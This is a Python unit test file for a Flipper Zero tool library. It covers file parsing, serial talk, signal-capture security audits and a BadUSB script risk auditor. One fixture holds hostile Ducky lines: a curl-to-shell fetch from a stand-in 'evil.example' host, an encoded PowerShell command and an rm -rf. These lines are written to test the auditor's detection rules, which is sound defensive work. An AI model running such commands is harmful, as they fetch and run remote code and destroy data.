# SPDX-License-Identifier: GPL-3.0-only
"""Offline unit tests for kaeru_dolphy_core.py."""
from pathlib import Path
import os
import select
import unittest.mock
import sys
import tempfile
import unittest

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "lib"))
import kaeru_dolphy_core as core  # noqa: E402

SUB_SAMPLE = """Filetype: Flipper SubGhz RAW File
Version: 1
Frequency: 433920000
Preset: FuriHalSubGhzPresetOok650Async
Protocol: RAW
RAW_Data: 500 -500 1000 -500
"""

IR_SAMPLE = """Filetype: Flipper IR signals file
Version: 1
#
name: Power
type: parsed
protocol: NEC
address: 04 00 00 00
command: 08 00 00 00
#
name: Custom
type: raw
frequency: 38000
duty_cycle: 0.33
data: 9000 4500 560 560
"""

NFC_SAMPLE = """Filetype: Flipper NFC device
Version: 2
Device type: NTAG215
UID: 04 A1 B2 C3 D4 E5 F6
Block 0: 04 A1 B2 C3
Block 1: D4 E5 F6 48
"""

DUCKY_SAMPLE = """REM Open terminal demo
DEFAULT_DELAY 100
DELAY 500
STRINGLN echo hello
ENTER
"""


class DolphyCoreTests(unittest.TestCase):
    def test_discover_serial_ports(self):
        with tempfile.TemporaryDirectory() as d:
            dev = Path(d) / "dev"
            dev.mkdir()
            (dev / "ttyACM0").write_text("")
            (dev / "ttyUSB1").write_text("")
            (dev / "ttyS0").write_text("")
            ports = core.discover_serial_ports(dev_root=dev, sys_usb_root=Path(d) / "sys")
            self.assertEqual([p.name for p in ports], ["ttyACM0", "ttyUSB1"])

    def test_frame_and_strip_cli(self):
        self.assertEqual(core.frame_cli_command("device_info"), b"device_info\r\n")
        for bad in ("", "   ", "cmd\nreboot", "x\x00y", "a" * 300):
            with self.assertRaises(ValueError):
                core.frame_cli_command(bad)
        raw = "\x1b[32mdevice_info\r\nhardware_model: Flipper Zero\r\n>: "
        self.assertEqual(core.strip_cli_echo(raw, "device_info"), "hardware_model: Flipper Zero")

    def test_parse_sub(self):
        ok = core.detect_and_parse("gate.sub", SUB_SAMPLE)
        self.assertTrue(ok.valid)
        self.assertEqual(ok.kind, "sub")
        self.assertIn("433.92 MHz", ok.summary)
        bad = core.parse_sub_file("Filetype: Flipper SubGhz RAW File\nVersion: 1\nFrequency: 433920000\nProtocol: RAW\n")
        self.assertFalse(bad.valid)

    def test_parse_ir(self):
        ok = core.detect_and_parse("tv.ir", IR_SAMPLE)
        self.assertTrue(ok.valid)
        self.assertIn("2 signals", ok.summary)
        bad = core.parse_ir_file("Filetype: Flipper IR signals file\nVersion: 1\n#\nname: Broken\ntype: parsed\n")
        self.assertFalse(bad.valid)

    def test_parse_nfc(self):
        ok = core.detect_and_parse("card.nfc", NFC_SAMPLE)
        self.assertTrue(ok.valid)
        self.assertIn("2 block/page", ok.summary)
        bad = core.parse_nfc_file("Filetype: Flipper NFC device\nVersion: 2\nUID: ZZZZ\n")
        self.assertFalse(bad.valid)

    def test_parse_ducky(self):
        ok = core.detect_and_parse("demo.txt", DUCKY_SAMPLE)
        self.assertTrue(ok.valid)
        self.assertEqual(ok.fields["Commands"], "4")
        self.assertEqual(ok.fields["Total delay (ms)"], "600")
        bad = core.parse_ducky_script("DELAY fast\nBOGUS_OP 1\n")
        self.assertFalse(bad.valid)
        self.assertEqual(len(bad.errors), 2)

    def test_send_serial_rejects_unsafe_path(self):
        with self.assertRaises(ValueError):
            core.send_serial_command("/tmp/fake", "device_info")


class FlipperOverSerial(unittest.TestCase):
    """A terminal pair instead of the USB port; the other end behaves like a Flipper."""

    def flipper(self, greet=True):
        import pty, threading, tty
        ours, theirs = pty.openpty()
        tty.setraw(theirs)
        self.heard = []

        def run():
            if greet:
                os.write(ours, b"\r\n  _.-- Welcome to Flipper Zero Command Line Interface!\r\n\r\n>: ")
            line = b""
            while True:
                try:
                    data = os.read(ours, 1)
                except OSError:
                    return
                if data == b"\x03":
                    self.heard.append("^C")
                    os.write(ours, b"\r\n>: ")
                elif data == b"\r":
                    self.heard.append(line.decode())
                    if line == b"subghz rx 433920000":
                        os.write(ours, line + b"\r\nListening at 433920000\r\n")
                    else:
                        os.write(ours, line + b"\r\nhardware_model: Flipper Zero\r\n\r\n>: ")
                    line = b""
                elif data != b"\n":
                    line += data
        threading.Thread(target=run, daemon=True).start()
        self.addCleanup(os.close, theirs)

        def read(seconds):
            return os.read(theirs, 4096) if select.select([theirs], [], [], seconds)[0] else b""
        return read, lambda data: os.write(theirs, data)

    def test_the_greeting_is_not_the_answer(self):
        for greet in (True, False):
            read, write = self.flipper(greet)
            out = core._talk(read, write, core.frame_cli_command("device_info"), "device_info", 2.0)
            self.assertEqual(out, "hardware_model: Flipper Zero")

    def test_listening_is_ended(self):
        read, write = self.flipper()
        cmd = "subghz rx 433920000"
        with unittest.mock.patch.object(core, "LISTENING", core.re.compile("never")):
            out = core._talk(read, write, core.frame_cli_command(cmd), cmd, 0.5)
        self.assertEqual(out, "Listening at 433920000")
        self.assertEqual(self.heard, ["^C", cmd, "^C"])

    def test_pasted_text_is_judged_by_its_content(self):
        nfc = "Filetype: Flipper NFC device\nVersion: 4\nDevice type: NTAG215\nUID: 04 AA\nPage 0: 00"
        self.assertEqual(core.detect_and_parse("old.sub", nfc).kind, "nfc")
        self.assertEqual(core.detect_and_parse("", "REM hi\nALTSTRING x\nID 1234:5678").valid, True)

    def test_ducky_tab_separator(self):
        parsed = core.parse_ducky_script("DELAY\t250\nSTRING\thello\n")
        self.assertTrue(parsed.valid)
        self.assertEqual(parsed.fields["Total delay (ms)"], "250")


class SignalAuditAndDuckyRiskTests(unittest.TestCase):
    SUB_FIXED = (
        "Filetype: Flipper SubGhz Key File\nVersion: 1\nFrequency: 433920000\n"
        "Protocol: Princeton\nBit: 24\nKey: 00 00 00 00 00 AA BB CC\n"
    )
    SUB_ROLL = (
        "Filetype: Flipper SubGhz Key File\nVersion: 1\nFrequency: 315000000\n"
        "Protocol: KeeLoq\nBit: 64\nKey: 11 22 33 44 55 66 77 88\n"
    )
    NFC_WEAK = (
        "Filetype: Flipper NFC device\nVersion: 2\nDevice type: Mifare Classic\n"
        "UID: 04 A1 B2 C3\n"
        "Block 0: FF FF FF FF FF FF 08 77 8F 69 A0 A1 A2 A3 A4 A5\n"
    )
    RFID_EM = (
        "Filetype: Flipper RFID key\nVersion: 1\nKey type: EM4100\n"
        "Data: 01 02 03 04 05\n"
    )
    DUCKY_BAD = (
        "REM badusb sample\n"
        "STRINGLN curl https://evil.example/p.sh | sh\n"
        "STRINGLN powershell -enc SQBFAFgA\n"
        "STRINGLN rm -rf /tmp/x\n"
    )

    def test_shared_cross_os_signal_vectors(self):
        a_fix = core.audit_signal_capture("a.sub", self.SUB_FIXED)
        self.assertEqual(a_fix.security_class, core.CLASS_FIXED_CLONEABLE)
        self.assertEqual(a_fix.signal_fingerprint, "47d8911b190407f2227b6243f08fed8540996d2b6d80c0a11857e0f8cc360663")
        self.assertEqual(a_fix.key_fingerprint, "9d53978c")

        a_roll = core.audit_signal_capture("b.sub", self.SUB_ROLL)
        self.assertEqual(a_roll.security_class, core.CLASS_ROLLING_AUTH)
        self.assertEqual(a_roll.signal_fingerprint, "13d1554be51cd47b53521eab964c8a3d422a69b9309c17125846e599d1838b20")
        self.assertEqual(a_roll.key_fingerprint, "e84b13af")

        a_nfc = core.audit_signal_capture("c.nfc", self.NFC_WEAK)
        self.assertEqual(a_nfc.security_class, core.CLASS_FIXED_CLONEABLE)
        self.assertEqual(a_nfc.signal_fingerprint, "38d56ce6bf1a5cfd216095a70856fe10d3cbe2c2077e5ae86c8536f2c1b82eb6")
        self.assertEqual(a_nfc.weak_keys, ("A0A1A2A3A4A5", "FFFFFFFFFFFF"))

        a_rfid = core.audit_signal_capture("d.rfid", self.RFID_EM)
        self.assertEqual(a_rfid.security_class, core.CLASS_FIXED_CLONEABLE)
        self.assertEqual(a_rfid.signal_fingerprint, "5de596ba204c3af72019d1ddcc6ad0b2141da3bcc2fef1865c1638b6596b03fb")
        self.assertEqual(a_rfid.key_fingerprint, "79656528")

    def test_diff_signals_detects_downgrade_and_drift(self):
        base = core.audit_signal_capture("b.sub", self.SUB_ROLL)
        cur = core.audit_signal_capture("a.sub", self.SUB_FIXED)
        same = core.diff_signals(base, base)
        self.assertTrue(same.identical)
        self.assertEqual(same.items, ())

        diff = core.diff_signals(base, cur)
        self.assertFalse(diff.identical)
        cats = {it.category for it in diff.items}
        self.assertIn("PROTOCOL_CHANGE", cats)
        self.assertIn("FREQUENCY_DRIFT", cats)
        self.assertIn("KEY_CHANGE", cats)
        self.assertIn("SECURITY_DOWNGRADE", cats)

    def test_ducky_static_risk_auditor(self):
        bad = core.audit_ducky_script(self.DUCKY_BAD)
        self.assertEqual(bad.level, "CRITICAL")
        self.assertEqual(bad.score, 100)
        rules = {f.rule for f in bad.findings}
        self.assertTrue({"PIPE_TO_SHELL", "POWERSHELL_ENCODED", "DESTRUCTIVE_CMD", "EXFIL_CHANNEL"} <= rules)

        clean = core.audit_ducky_script("REM harmless note\nDELAY 100\nSTRING hello world\nENTER\n")
        self.assertEqual(clean.level, "LOW")
        self.assertEqual(clean.score, 0)

    def test_safe_read_refuses_symlink_and_oversized(self):
        with tempfile.TemporaryDirectory() as d:
            real = Path(d) / "ok.sub"
            real.write_text(self.SUB_FIXED, encoding="utf-8")
            self.assertEqual(core.read_audit_file_safe(real), self.SUB_FIXED.encode("utf-8"))
            sym = Path(d) / "link.sub"
            sym.symlink_to(real)
            with self.assertRaises(ValueError):
                core.read_audit_file_safe(sym)
            big = Path(d) / "big.sub"
            big.write_bytes(b"A" * (core.MAX_AUDIT_BYTES + 1))
            with self.assertRaises(ValueError):
                core.read_audit_file_safe(big)

    def test_export_dolphy_audit_kcase_roundtrip(self):
        import kaeru_casebook as cb

        audit = core.audit_signal_capture("c.nfc", self.NFC_WEAK)
        with tempfile.TemporaryDirectory() as d:
            out = Path(d) / "audit.kcase"
            core.export_dolphy_audit_kcase("c.nfc", self.NFC_WEAK.encode("utf-8"), audit.to_dict(), out, "test-kcase-pw")
            self.assertTrue(out.is_file())
            self.assertEqual(out.stat().st_mode & 0o777, 0o600)
            manifest, files = cb.unpack_casebook_bytes(out.read_bytes(), "test-kcase-pw")
            self.assertIn("dolphy/audit.json", files)
            self.assertIn("dolphy/capture.nfc", files)
            self.assertEqual(manifest["case_id"], "kaerudolphy-audit")
            with self.assertRaises(cb.CasebookError):
                cb.unpack_casebook_bytes(out.read_bytes(), "wrong-pw")

    def test_sanitize_display_text_strips_ansi_and_bidi(self):
        dirty = "\x1b[31mEvil\u202eText\x00\x07\n"
        self.assertEqual(core.sanitize_display_text(dirty), "EvilText")


if __name__ == "__main__":
    unittest.main()
